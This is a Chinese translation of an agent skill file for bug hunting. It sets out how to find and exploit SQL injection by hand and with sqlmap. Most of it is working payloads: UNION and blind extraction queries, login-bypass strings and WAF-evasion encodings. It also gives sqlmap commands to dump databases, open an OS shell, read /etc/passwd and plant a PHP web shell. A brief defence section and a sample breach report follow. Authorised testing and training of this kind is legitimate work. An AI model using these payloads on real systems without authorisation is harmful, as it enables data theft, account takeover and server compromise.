---
name: sqli-manual-and-automated
title: SQL 注入 — 手工与自动化
description: 使用手工技术与自动化工具检测并利用 SQL 注入漏洞。在测试 Web 应用是否存在数据库注入缺陷时使用本技能，包括基于 UNION、基于报错、布尔盲注、时间盲注与带外 SQL 注入。涵盖 WAF 绕过、二次注入、认证绕过，以及使用 sqlmap 完整提取数据库。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [sql-injection, sqli, database-exploitation, union-injection, blind-sqli, sqlmap, authentication-bypass, bug-bounty]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/sqli-manual-and-automated/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# SQL 注入 — 手工与自动化

## 使用场景
- 在测试与 SQL 数据库交互的 Web 应用时
- 当用户输入被反射到数据库查询中时（搜索、登录、过滤、排序）
- 当你在应用响应中看到数据库错误信息时
- 在测试接受结构化查询参数的 API 端点时
- 当登录表单未使用参数化查询时

## 前置条件
- 用于请求拦截的 Burp Suite Pro/Community
- 用于自动化注入与提取的 `sqlmap`
- 理解 SQL 语法（MySQL、PostgreSQL、MSSQL、Oracle）
- 目标必须使用 SQL 数据库后端

## 工作流程

### 阶段 1：检测与指纹识别

```bash
# 步骤 1：注入特殊字符以触发报错
# 单引号（最常见）
https://target.com/product?id=1'

# 双引号
https://target.com/product?id=1"

# 分号（堆叠查询）
https://target.com/product?id=1;

# 注释标记
https://target.com/product?id=1--
https://target.com/product?id=1#

# 步骤 2：基于布尔的检测
# 真条件（应返回正常页面）：
https://target.com/product?id=1 AND 1=1
# 假条件（应返回不同/空页面）：
https://target.com/product?id=1 AND 1=2

# 如果响应不同 → 确认存在 SQL 注入

# 步骤 3：基于时间的检测（用于盲注 SQLi）
# MySQL:
https://target.com/product?id=1 AND SLEEP(5)--
# MSSQL:
https://target.com/product?id=1; WAITFOR DELAY '0:0:5'--
# PostgreSQL:
https://target.com/product?id=1; SELECT pg_sleep(5)--

# 步骤 4：数据库指纹识别
# MySQL:  SELECT @@version
# MSSQL:  SELECT @@version
# Oracle: SELECT banner FROM v$version
# PostgreSQL: SELECT version()
```

### 阶段 2：基于 UNION 的提取

```sql
-- 步骤 1：确定列数
ORDER BY 1--    -- OK
ORDER BY 2--    -- OK
ORDER BY 3--    -- ERROR → 2 columns

-- 步骤 2：寻找可显示列
UNION SELECT NULL,NULL--
UNION SELECT 'a',NULL--
UNION SELECT NULL,'a'--

-- 步骤 3：提取数据库信息
-- MySQL:
UNION SELECT @@version, database()--
UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema=database()--
UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--
UNION SELECT username,password FROM users--

-- PostgreSQL:
UNION SELECT version(), current_database()--
UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema='public'--

-- MSSQL:
UNION SELECT @@version, DB_NAME()--
UNION SELECT name,NULL FROM sysobjects WHERE xtype='U'--

-- Oracle:
UNION SELECT banner,NULL FROM v$version--
UNION SELECT table_name,NULL FROM all_tables--
```

### 阶段 3：盲注提取

```sql
-- 基于布尔的盲注（逐字符提取数据）
-- 提取数据库名的第 1 个字符：
AND (SELECT SUBSTRING(database(),1,1))='a'--
AND (SELECT SUBSTRING(database(),1,1))='b'--
-- ... 持续尝试直到响应发生变化

-- 二分查找（更快）：
AND (SELECT ASCII(SUBSTRING(database(),1,1))) > 64--   -- m 或更大？
AND (SELECT ASCII(SUBSTRING(database(),1,1))) > 96--   -- a-z 范围？
AND (SELECT ASCII(SUBSTRING(database(),1,1))) > 112--  -- p 或更大？
-- 逐步缩小到确切字符

-- 基于时间的盲注：
AND IF((SELECT SUBSTRING(database(),1,1))='a', SLEEP(3), 0)--
AND IF((SELECT SUBSTRING(database(),1,1))='s', SLEEP(3), 0)--
```

### 阶段 4：认证绕过

```sql
-- 经典登录绕过
-- 用户名字段：
admin'--
admin'/*
' OR '1'='1
' OR '1'='1'--
') OR ('1'='1
admin' OR '1'='1'#

-- 密码字段：
' OR '1'='1'--
anything' OR '1'='1'--

-- 组合（用户名：admin'--，密码：anything）
-- 查询变为：SELECT * FROM users WHERE username='admin'--' AND password='anything'
-- 密码检查被注释掉

-- 高级绕过：
' UNION SELECT 1,'admin','password_hash' FROM dual--
```

### 阶段 5：使用 sqlmap 进行自动化利用

```bash
# 基础扫描
sqlmap -u "https://target.com/product?id=1" --batch --dbs

# 带认证
sqlmap -u "https://target.com/product?id=1" \
  --cookie="session=abc123" \
  --batch --dbs

# 从 Burp 请求文件（最可靠）
sqlmap -r request.txt --batch --dbs

# 完整数据库导出
sqlmap -r request.txt --batch -D target_db --tables
sqlmap -r request.txt --batch -D target_db -T users --dump

# WAF 绕过
sqlmap -r request.txt --batch --tamper=space2comment,between,randomcase \
  --random-agent --delay=2

# 操作系统 shell（如果支持堆叠查询 + 文件权限）
sqlmap -r request.txt --batch --os-shell

# 文件读取/写入
sqlmap -r request.txt --batch --file-read="/etc/passwd"
sqlmap -r request.txt --batch --file-write="shell.php" --file-dest="/var/www/html/shell.php"

# POST 参数
sqlmap -u "https://target.com/login" \
  --data="username=admin&password=test" \
  -p username --batch --dbs

# 提高 risk 与 level 以进行彻底测试
sqlmap -r request.txt --batch --level=5 --risk=3 --dbs
```

### 阶段 6：WAF 绕过技巧

```sql
-- 空格的替代写法
/**/SELECT/**/username/**/FROM/**/users
SELECT%09username%09FROM%09users   -- Tab
SELECT%0Ausername%0AFROM%0Ausers   -- Newline

-- 大小写变换
SeLeCt UsErNaMe FrOm UsErS

-- 双重编码
%2527 → %27 → '

-- 空字节
%00' OR 1=1--

-- 注释注入
UN/**/ION SE/**/LECT

-- HPP（HTTP 参数污染）
?id=1&id=UNION&id=SELECT

-- 分块传输编码（在 POST 请求体中）

-- 使用 sqlmap tamper 脚本：
sqlmap -r r.txt --tamper=apostrophemask,between,charencode,equaltolike,greatest,halfversionedmorekeywords,modsecurityversioned,percentage,randomcase,space2comment,space2dash,space2mssqlblank,space2mysqldash,unionalltounion,unmagicquotes
```


## 🔵 蓝队检测
- **参数化查询**：使用预编译语句——绝不要将用户输入拼接到 SQL 中
- **WAF 规则**：检测常见 SQLi 模式（UNION SELECT、OR 1=1、SLEEP() 等）
- **输入校验**：对预期字符做白名单（数字 ID 应只接受数字）
- **数据库监控**：对异常查询、批量数据提取或结构枚举发出告警
- **最小权限**：数据库用户应仅拥有最低必需权限
- **错误处理**：绝不要向用户暴露原始数据库错误

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| UNION 注入 | 将攻击者的 SELECT 与原始查询合并以提取数据 |
| 基于报错 | 强制数据库报错，从错误信息中泄露数据 |
| 布尔盲注 | 通过应用真/假行为差异推断数据 |
| 时间盲注 | 通过响应时间延迟推断数据 |
| 带外（Out-of-band） | 通过 DNS 或 HTTP 将数据外带到攻击者控制的服务器 |
| 堆叠查询 | 执行以分号分隔的多条 SQL 语句 |
| 二次注入 | Payload 先被存储，随后在另一条查询中被使用时执行 |

## 输出格式
```
SQL 注入报告
====================
标题：产品搜索中的基于 UNION 的 SQL 注入
严重程度：CRITICAL（CVSS 9.8）
端点：GET /api/products?category=
参数：category
DBMS：MySQL 8.0.32

已提取数据：
- 数据库：production_db
- 表：users、orders、payments、sessions
- users 表：45,000 条记录（username、email、password_hash、role）
- payment 表：信用卡数据（违反 PCI）

影响：
- 数据库完全失陷
- 45,000 名用户的 PII/PCI 数据泄露
- 可能通过 INTO OUTFILE 执行操作系统命令
- 已确认可实现认证绕过

修复建议：
1. 使用参数化查询 / 预编译语句
2. 实施输入校验（白名单允许的字符）
3. 对数据库用户应用最小权限原则
4. 部署用于检测 SQL 注入的 WAF 规则
5. 从生产环境移除详细的错误信息
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP: [SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- PortSwigger: [SQL Injection Labs](https://portswigger.net/web-security/sql-injection)
- sqlmap: [Official Documentation](https://sqlmap.org/)
- PayloadsAllTheThings: [SQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/sqli-manual-and-automated/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
